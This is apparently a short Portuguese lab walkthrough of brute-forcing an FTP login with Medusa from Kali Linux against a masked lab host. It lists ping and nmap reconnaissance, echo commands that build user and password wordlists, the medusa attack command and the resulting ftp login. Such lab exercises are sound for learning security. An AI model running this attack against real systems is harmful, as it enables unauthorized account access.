# Ataque-de-força-bruta-com-medusa
# Iremos fazer um ataque de força bruta para conseguir o login e a senha do medusa,atravez do kali linux
ping -c 3 192.168.x.x  
# Utilizamos esse codigo para obter respostas de comunicação entre as maquinas.
nmap -sV -p 21,22,80,445,139 192.168.x.x
# Com esse cogigo encontramos as portas que estao com vulnerabilidas e em aberto.
echo -e "user\msfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
# Esse comando é utilizado para criar pastas onde ficaram armazenados os logins e senhas de possivel acesso.
medusa -h 192.168.x.x  -U users.txt -P pass.txt -M ftp -t 6
# Nosso grande comando de ataque, usando ele vai aparecer uma lista de junções de users e password.
# Quando aparecer a palavra SUCCESS, significa que o ataque foi bem sucedido.
ftp 192.168.x.x
# Usando esse comando ja consgue ter acesso ao name e password, com as combinações ja encontradas só digita.
Login sucessful 
# Parabéns ataque realizado !
